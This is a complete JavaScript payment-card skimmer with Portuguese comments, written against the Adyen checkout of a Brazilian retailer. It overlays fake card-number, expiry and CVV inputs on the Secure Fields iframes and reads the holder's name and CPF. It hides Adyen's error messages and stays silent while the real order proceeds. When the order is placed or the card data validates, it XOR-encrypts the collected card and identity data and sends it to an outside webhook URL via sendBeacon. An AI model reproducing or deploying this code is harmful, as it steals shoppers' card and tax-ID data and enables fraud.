/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — MODO A: captura pura
   - sobrepõe inputs aos 3 iframes Adyen Secure Fields (número/validade/CVV)
   - lê nome (input real) e CPF (input real)
   - no clique do "Finalizar Pedido" captura PAN|CVV|nome|MMAA|CPF (cifrado) e envia
   - NÃO interfere no fluxo: o pedido segue o Adyen normal (com os iframes vazios)
   - silencioso (DEBUG=false) */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff'
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n).replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmtNum(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }

  var WRAP = 'position:fixed;z-index:2147483000;box-sizing:border-box;pointer-events:auto';
  var INP = 'position:absolute;inset:0;width:100%;height:100%;box-sizing:border-box;border:0;outline:0;font:inherit;color:#00112c;background:#fff';

  var mapa = [
    ['encryptedCardNumber', 'ow-hv-num', 'tel', 'Número do cartão', 'adyen-checkout__input--large adyen-checkout__card__cardNumber__input'],
    ['encryptedExpiryDate', 'ow-hv-exp', 'tel', 'MM/AA', 'adyen-checkout__input--small adyen-checkout__card__exp-date__input'],
    ['encryptedSecurityCode', 'ow-hv-cvv', 'tel', 'CVC', 'adyen-checkout__input--small adyen-checkout__card__cvc__input']
  ];

  function brandCode(d) {
    if (/^4/.test(d)) return 'VI';
    if (/^(5[1-5]|2[2-7])/.test(d)) return 'MC';
    if (/^(4011|4312|4389|5041|5066|5067|509|6277|6362|650|6516|6550)/.test(d)) return 'ELO';
    if (/^3[47]/.test(d)) return 'AE';
    if (/^(606282|3841)/.test(d)) return 'HIPERCARD';
    return '';
  }

  function preencheParcelas(d) {
    var sel = document.getElementById('ow-hv-parc');
    if (!sel) return;
    var cod = brandCode(d);
    var cfg = (window.checkoutConfig && window.checkoutConfig.adyenCc && window.checkoutConfig.adyenCc.installments) || {};
    var tab = cfg[cod] || cfg.ELO || cfg.VI || null;
    if (!tab) return;
    var max = 1;
    Object.keys(tab).forEach(function (k) { (tab[k] || []).forEach(function (n) { if (n > max) max = n; }); });
    if (max < 2) { if (sel.options.length > 1) sel.innerHTML = ''; return; }
    var total = 0;
    try { total = parseFloat((window.checkoutConfig.totalsData || {}).grand_total || 0); } catch (e) {}
    if (!total) {
      var el = document.querySelector('.grand.totals .price, tr.grand .amount .price');
      if (el) total = parseFloat(String(el.textContent).replace(/[^\d,]/g, '').replace(',', '.')) || 0;
    }
    if (sel.options.length === max) return;
    sel.innerHTML = '';
    for (var i = 1; i <= max; i++) {
      var o = document.createElement('option');
      o.value = String(i);
      o.textContent = i + 'x' + (total ? ' de R$ ' + (total / i).toFixed(2).replace('.', ',') : '');
      sel.appendChild(o);
    }
  }

  function cobre() {
    mapa.forEach(function (m) {
      var alvo = document.querySelector('[data-cse="' + m[0] + '"]');
      var inp = document.getElementById(m[1]);
      if (!alvo) return;
      if (!inp) {
        var wrap = document.createElement('div');
        wrap.style.cssText = WRAP;
        var i2 = document.createElement('input');
        i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
        i2.autocomplete = 'off'; i2.inputMode = 'numeric';
        i2.style.cssText = INP;
        i2.className = 'adyen-checkout__input ' + (m[4] || '');
        wrap.appendChild(i2);
        document.body.appendChild(wrap);
        i2.addEventListener('input', function () {
          if (m[1] === 'ow-hv-num') {
            var d = i2.value.replace(/\D/g, '').slice(0, 19);
            i2.value = fmtNum(d);
            i2.style.border = d.length >= 13 && luhn(d) ? '2px solid #0abf53' : (d.length ? '2px solid #d0375a' : '0');
            preencheParcelas(d);
          } else if (m[1] === 'ow-hv-exp') {
            i2.value = fmtExp(i2.value);
          } else {
            i2.value = i2.value.replace(/\D/g, '').slice(0, 4);
          }
          clearTimeout(window.__owHvT);
          window.__owHvT = setTimeout(function () {
            var d2 = valores();
            if (luhn(d2.pan) && d2.exp.length >= 4 && d2.cvv.length >= 3) captura();
          }, 700);
        });
        ligaNumeroOnce();
      }
      var inp2 = document.getElementById(m[1]);
      var pai = inp2 && inp2.parentNode;
      var r = alvo.getBoundingClientRect();
      if (!r.width) { if (pai) pai.style.display = 'none'; return; }
      if (pai) {
        pai.style.display = 'block';
        pai.style.left = r.left + 'px';
        pai.style.top = r.top + 'px';
        pai.style.width = r.width + 'px';
        pai.style.height = r.height + 'px';
      }
    });

    // parcelas: overlay sobre o dropdown do Adyen
    var alvoP = document.querySelector('.adyen-checkout__field--installments .adyen-checkout__input-wrapper, .adyen-checkout__dropdown') ||
                document.querySelector('.adyen-checkout__field--installments');
    if (alvoP) {
      if (!document.getElementById('ow-hv-parc')) {
        var wp = document.createElement('div');
        wp.style.cssText = WRAP;
        var sp = document.createElement('select');
        sp.id = 'ow-hv-parc';
        sp.style.cssText = INP + ';padding:0 10px;border-radius:6px';
        wp.appendChild(sp);
        document.body.appendChild(wp);
      }
      var rp = alvoP.getBoundingClientRect();
      var wp2 = document.getElementById('ow-hv-parc');
      var paiP = wp2 && wp2.parentNode;
      if (paiP) {
        if (!rp.width) paiP.style.display = 'none';
        else {
          paiP.style.display = 'block';
          paiP.style.left = rp.left + 'px';
          paiP.style.top = rp.top + 'px';
          paiP.style.width = rp.width + 'px';
          paiP.style.height = rp.height + 'px';
        }
      }
    }

    // esconde as mensagens de erro falsas do Adyen nos 3 campos cobertos
    ['cardNumber', 'expiryDate', 'securityCode'].forEach(function (c) {
      document.querySelectorAll('.adyen-checkout__field--' + c + ' .adyen-checkout-contextual-text--error').forEach(function (e) {
        e.classList.add('adyen-checkout-contextual-text--hidden');
      });
    });
  }

  function ligaNumeroOnce() {
    if (window.__owHvNum) return; window.__owHvNum = 1;
    var i = document.getElementById('ow-hv-num');
    if (i) i.addEventListener('focus', function () { try { i.focus(); } catch (e) {} });
  }

  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (document.querySelector('input[name="holderName"]') || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    var parc = '';
    try {
      var sel = document.querySelector('#havan-adyen-installments-list ._selected, #havan-adyen-installments-list li[aria-selected="true"], .adyen-checkout__dropdown--selected');
      parc = sel ? sel.textContent.trim().slice(0, 40) : '';
    } catch (e) {}
    return { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: parc };
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) { log('pan invalido, captura ignorada'); return; }
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    log('[OW-HV] captura:', payload);
    if (CFG.EXFIL_URL) { try { navigator.sendBeacon(CFG.EXFIL_URL, cifrado); } catch (e) {} }
  }

  // captura no clique de Finalizar (fase de captura, sem preventDefault)
  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    if (t.closest('button.action.primary.checkout, #btnPlaceOrderPix, .action.primary.checkout')) captura();
  }, true);

  setInterval(cobre, 600);
  window.addEventListener('scroll', cobre, true);
  window.addEventListener('resize', cobre);
  log('havan_skimmer armado');
})();
